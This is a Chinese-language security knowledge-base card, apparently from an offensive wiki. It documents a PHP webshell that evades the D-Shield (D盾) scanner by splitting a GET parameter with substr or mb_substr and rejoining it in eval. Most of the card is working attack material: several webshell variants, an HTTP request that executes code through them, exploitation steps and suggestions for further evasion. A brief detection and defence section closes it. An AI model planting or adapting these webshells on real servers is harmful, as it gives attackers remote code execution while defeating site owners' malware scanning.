---
id: web-php-rce-webshell-substr-split-concat-eval-dshield-evasion
title: PHP WebShell 免杀：请求参数经 substr/mb_substr 切成首字符与剩余段，再 eval($a.$b) 拼回执行，打断 D盾对 eval(用户输入) 的特征追踪
type: scenario
domain: web
path: web/php/rce
technique: substr-split-concat-eval-webshell-evasion
tags:
- php
- webshell
- evasion
- dshield
- substr
- mb-substr
- eval
- static-detection
- bypass
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1333
  verified_at: '2026-12-16T21:32:53+08:00'
  notes: 已对照原文与 4 张截图逐项核对：图 01 原贴两种代码（substr(,0,1)+substr(,1,9999) eval(.$b) 与三段 substr(...,1,2)... eval(.$b.$c)）；图 02 D盾更新服务 19-04-12 18:13/查杀库 20190412142143/规则库 20190412174801；图 03 扫描结束 检测文件数 2 发现可疑文件 0 用时 0.00 秒、Notepad++ 1.php 代码逐行一致；图 04 http://localhost/fun/1.php?1=phpinfo(); 返回 PHP Version 5.5.30。正文 mb_substr 变体与旧法（$b=''/null/\n）对照亦一致。无来源 URL/论坛名/作者/文章 ID/比赛名，domain 与 path 首段一致（web/php/rce），affected_versions 未设正确（仅有 D盾库日期与 PHP 5.5.30 测试环境，不构成受影响版本）；dedup 自命中 1 条，related 18 条均为其他免杀原语（填充/substr 恒等变换、按位取反、自定义编码、ROT13 等），非同链，判 new 成立。
url: /docs/web/php/rce/web-php-rce-webshell-substr-split-concat-eval-dshield-evasion/
draft: false
kb_aliases:
- substr 拆分参数 eval 拼接免杀
- eval($a.$b) 过 D盾
- mb_substr 免杀
- 切三段 substr eval
- D盾 0 检出 eval 拼接马
- substr($m,0,1) substr($m,1,9999)
---

## 一句话结论

常规 `$a=$_GET['1']; eval($a);` 以及 `$b=''`/`$b=null`/`$b="\n"` 配 `eval($a.$b)`、`eval($b.=$a)` 已被 D盾报一级或直接查杀；改用 `$m=$_GET['1']; $a=substr($m,0,1); $b=substr($m,1,9999); eval($a.$b);`——先把请求参数切成「首字符」与「剩余串」两段、再在 eval 里拼回——D盾扫描结果 0 个可疑文件；请求 `1.php?1=phpinfo();` 时 `$a='p'`、`$b='hpinfo();'`，`eval('phpinfo();')` 正常执行。三段式 `$a=substr($m,0,1); $b=substr($m,1,2); $c=substr($m,2,9999); eval($a.$b.$c);` 与 `mb_substr` 版本同理。

## 原理

- **被绕过的检测模型**：D盾等 PHP Webshell 静态查杀对一句话木马主要匹配 `eval/assert` 直接接收请求变量的形态（`eval($_GET[...])`、`eval($a)` 且 `$a` 直接由 `$_GET` 赋值）以及简单的常量拼接推断。源码中一旦出现「eval 的参数可被追踪到用户输入」就会被标可疑。
- **切片打断数据流**：`$a=substr($m,0,1); $b=substr($m,1,9999);` 之后，两个变量各自只持有输入的一部分，单独的 `$a`/`$b` 都不像完整可执行代码；`eval($a.$b)` 处看到的只是两个经 `substr` 变换过的变量，没有从 `$_GET` 到 eval 参数的直连赋值链，静态规则匹配不到「一句话」特征。
- **运行时拼回原串**：`substr($m,0,1).substr($m,1,9999)` 等于 `$m`，eval 拿到的是完整用户输入，语义上没有限制；首字符归入 `$a`（本例 payload `phpinfo();` 的首字母 `p`）、其余归 `$b`，切分点可任意调整。
- **mb_substr 同样可行**：`mb_substr($m,0,1)`/`mb_substr($m,1,9999)` 与 `substr` 对 ASCII payload 等价（多字节场景按字符计数），替换后仍可通过同一检测。
- **时效性**：原文原贴称「昨天刚发一个帖子就被 D盾杀了……看样子是盯上了特征码而非规律」，本手法依赖当时 D盾未把「substr 切片 + eval 拼接」纳入规则（截图为查杀库 20190412142143 / 规则库 20190412174801），后续规则更新可能失效；本质是查杀器的特征盲区，不是目标漏洞。

## 触发条件

- 目标存在 PHP 文件写入点（上传、写入、模板编辑等），需要先让 WebShell 文件通过 D盾或类似的 PHP 关键字/浅层数据流静态查杀；
- 落盘文件可被 PHP 解析执行（`.php`/可包含），PHP 版本支持 `eval`（语言构造器）；
- 攻击者可用 GET/POST 参数提交任意 PHP 代码作为 `eval` 的输入。

## 利用步骤

1. 先验证常规一句话/简单拼接会被查杀：`$a=$_GET['1']; eval($a);` 或 `$b=''; $a=$_GET['1']; eval($a.$b);` 在 D盾中报一级/被查杀。
2. 写入切片拼接马：
   ```php
   <?php
   $m=$_GET['1'];
   $a=substr($m,0,1);
   $b=substr($m,1,9999);
   eval($a.$b);
   ?>
   ```
3. 用 D盾扫描该目录：原文实测扫描 2 个文件、发现可疑文件 0 个、用时 0.00 秒。
4. 访问 `1.php?1=phpinfo();`：`$a='p'`、`$b='hpinfo();'`，页面输出了 phpinfo（原文 PHP 5.5.30）。
5. 若后续被加入特征，改为三段/多段切分（`substr($m,0,1)`、`substr($m,1,2)`、`substr($m,2,9999)`）或把 `substr` 换成 `mb_substr`，并记住执行成功不等于持久免杀。

## PoC

```php
<?php
$m = $_GET['1'];
$a = substr($m, 0, 1);
$b = substr($m, 1, 9999);
eval($a . $b);
?>
```

```http
GET /fun/1.php?1=phpinfo(); HTTP/1.1
Host: localhost
```

三段式（原贴给出的「被查杀后的新方法」）与 mb_substr 变体：

```php
<?php
$m=$_GET['1'];
$a=substr($m,0,1);
$b=substr($m,1,2);
$c=substr($m,2,9999);
eval($a.$b.$c);
?>
```

```php
<?php
$m=$_GET['1'];
$a=mb_substr($m,0,1);
$b=mb_substr($m,1,9999);
eval($a.$b);
?>
```

## 变体与关联

- **同族既有卡**：`web-php-rce-webshell-eval-assert-argument-padding-substr-evasion`（eval/assert 参数用注释/冗余代码填充、在赋值与 sink 间插入一次 `substr($name,0)` 身份变换、常量串加函数传参）、`web-php-rce-webshell-pack-hex-substr-param-encode`（`substr($v,$num,-$num)` 掐头去尾 + `pack('H*')` + base64 往返）、`web-php-rce-iterator-webshell-split-reassemble`（迭代器拆分重组函数名）、`web-php-rce-webshell-eval-assert-variable-function-version`（eval/assert 可变函数与版本限制）。
- **变体**：切分点可改（首字符/前两字符/任意偏移），段数可增；`substr` 换 `mb_substr`/`substr_replace`/`str_split`+`implode`；参数来源换 `$_POST`/`$_COOKIE`/`php://input`；配合 `call_user_func` 等包装器可叠加绕过。
- **边界**：只影响静态扫描（且只在规则未收录该形态时有效）；动态查杀/RASP/行为监控在 eval 执行时仍可命中；D盾更新规则后可能失效，需实测确认。

## 检测与防御

- **检测**：关注 `eval` 参数由 `substr`/`mb_substr`/`str_split`/`explode` 等切片结果拼接而来，或多个变量来自同一请求参数；对 eval 执行后的行为（phpinfo、系统命令、文件操作）做运行时监控；结合 AST/污点分析识别「请求参数→切片→拼接→eval」。
- **防御**：不依赖关键字静态查杀作为唯一边界；上传目录不可执行（开放 `open_basedir`、禁止上传目录 PHP 解析）、文件完整性监控、RASP/禁用危险函数（不彻底）、Web 容器最小权限；对 WebShell 用语义/动态分析而非仅特征码。
